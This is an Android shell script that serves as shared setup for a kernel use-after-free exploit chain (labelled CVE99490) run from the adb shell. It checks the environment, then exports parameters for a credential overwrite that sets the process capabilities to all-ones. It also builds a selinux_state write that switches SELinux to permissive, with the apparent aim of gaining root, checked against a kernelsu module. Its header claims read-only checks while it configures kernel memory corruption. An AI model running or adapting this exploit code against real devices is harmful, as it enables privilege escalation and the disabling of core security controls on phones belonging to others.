#!/system/bin/sh
# Shared setup for the two race scripts.  Sourced by race_a.sh / race_b.sh.
# It only performs read-only checks and exports the common P3 environment.

D=${D:-/data/local/tmp/iq15/99490}
PROFILE=${PROFILE:-$D/work/p99490.txt}
BIN=${BIN:-$D/tools/cve99490}
CHAIN_ENV=${CHAIN_ENV:-$D/work/chain.env}
BOOT_MARKER=${BOOT_MARKER:-/data/local/tmp/p99490.boot}
POISON_MARKER=${POISON_MARKER:-/data/local/tmp/p99490.poison}

die() {
    echo "chain: $*" >&2
    exit 2
}

for f in "$CHAIN_ENV" "$PROFILE" "$BIN"; do
    [ -e "$f" ] || die "missing $f"
done
[ -x "$BIN" ] || die "not executable: $BIN"
[ -w /dev/uhid ] || die "/dev/uhid is not writable (need shell in uhid group)"
[ "$(id -u)" = "2000" ] || die "run from uid 2000 shell, got $(id -u)"
ctx=$(cat /proc/self/attr/current 2>/dev/null)
case "$ctx" in
    u:r:shell:s0*) : ;;
    *) die "run from u:r:shell:s0, got '$ctx'" ;;
esac
# The shell domain cannot read modules_disabled on this build (owner-only).
# Only reject a known non-zero value; unknown is surfaced by the precheck.
md=$(cat /proc/sys/kernel/modules_disabled 2>/dev/null)
if [ -n "$md" ] && [ "$md" != "0" ]; then
    die "kernel.modules_disabled=$md"
fi

# Load target constants (RELEASE, SELINUX_STATE_LINK, VR_LINK, NHLE_LINK, ...).
. "$CHAIN_ENV"

krel=$(uname -r)
[ "$krel" = "$RELEASE" ] || die "kernel '$krel' != profile '$RELEASE'"
prof_rel=$(sed -n 's/^release=//p' "$PROFILE" | head -1)
[ "$prof_rel" = "$RELEASE" ] || die "profile release '$prof_rel' != chain.env '$RELEASE'"

# A poison marker for this boot must stop us before anything touches the UAF.
bid=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
psn=$(cat "$POISON_MARKER" 2>/dev/null)
[ "$psn" = "$bid" ] && die "this boot is poisoned ($POISON_MARKER); reboot"

# The chain caller writes this marker immediately before race A.  The marker
# is intentionally required here so that an accidental direct invocation
# cannot consume a clean boot.
mk=$(cat "$BOOT_MARKER" 2>/dev/null)
[ "$mk" = "$bid" ] || die "boot marker missing/stale; stage and fire from the chain caller"

grep -q '^kernelsu ' /proc/modules && die "kernelsu already loaded; this boot is not clean"
pov=$(cat /proc/sys/kernel/panic_on_warn 2>/dev/null)
[ -n "$pov" ] && [ "$pov" != "0" ] && die "panic_on_warn=$pov; refusing the fake path"

export CVE99490_PROFILE="$PROFILE"
export WACOM_99490_RACE=1 WORKTOUCH_RACE=1 WTRACE_UDP=1
export P3_CREDLEAK=1 P3_WOFF="${CRED_OFF:-0x38}" P3_WRSIZE=0 P3_WMULTI=1
export P3_WSPECS='0:32:2,64:32:4,192:8:2'
export P3_SETUID=1 P3_SKIP_SETUID=1
: "${P3_PHASE4_MS:=400}"
: "${P3_PHASE4_SIG:=1}"
: "${P3_PHASE4_QUIET_MS:=30}"
: "${P3_POSTREPORT_MS:=60}"
: "${P3_POSTREPORT_POLL:=1}"
: "${P3_REPORT_RETRY:=2}"
: "${P3_REPORT_RETRY_MS:=60}"
: "${P3_TEAR_POLL:=1}"
: "${P3_MISS_HOLD_MS:=150}"
: "${P3_CLEANDELAY_MS:=200}"
: "${P3_CRED_TRIES:=3}"
export P3_PHASE4_MS P3_PHASE4_SIG P3_PHASE4_QUIET_MS
export P3_POSTREPORT_MS P3_POSTREPORT_POLL P3_REPORT_RETRY P3_REPORT_RETRY_MS
export P3_TEAR_POLL P3_MISS_HOLD_MS P3_CLEANDELAY_MS P3_CRED_TRIES

# 16 bytes of ff as a hex string.  Field 1 writes this to cred+0x38..+0x47:
# cap_permitted and cap_effective both become 0xffff_ffff_ffff_ffff.
FF16='ffffffffffffffffffffffffffffffff'

# Build the 8-byte selinux_state write.  This matches the harness's
# selinux_state_bytes(false): enforcing=0, initialized=1, policycap[0..5] read
# from the live policy.  Keeping initialized=1 is deliberate; leaving it 0 is
# the historical cause of unlabeled inodes/data loss.
build_selinux_hex() {
    if [ -n "${SELINUX_STATE_HEX:-}" ]; then
        SELHEX=$SELINUX_STATE_HEX
    else
        base=/sys/fs/selinux/policy_capabilities
        SELHEX='0001'
        # ONLY the first six policycap bytes are written by our 8-byte
        # selinux_state template (enforcing, initialized, caps 0..5).
        # Other policy_capabilities files may be absent or unreadable.
        for name in \
            network_peer_controls \
            open_perms \
            extended_socket_class \
            always_check_network \
            cgroup_seclabel \
            nnp_nosuid_transition; do
            v=$(cat "$base/$name" 2>/dev/null)
            case "$v" in
                0) val='00' ;;
                1) val='01' ;;
                *) die "cannot read policy capability $name (set SELINUX_STATE_HEX to override)" ;;
            esac
            SELHEX="${SELHEX}${val}"
        done
    fi
    case "$SELHEX" in
        *[!0-9a-fA-F]*) die "SELINUX_STATE_HEX is not hex" ;;
    esac
    [ "${#SELHEX}" -eq 16 ] || die "SELINUX_STATE_HEX must be 16 hex chars"
    case "$SELHEX" in
        0001*) : ;;
        *) die "selinux_state template must start 0001 (enforcing=0, initialized=1)" ;;
    esac
}

# Make a short metadata line without dumping environment secrets.
meta_env() {
    echo "WSPECS=$P3_WSPECS"
    echo "FF16=$FF16"
    echo "D=$D"
    echo "BIN=$BIN"
    echo "PROFILE=$PROFILE"
}
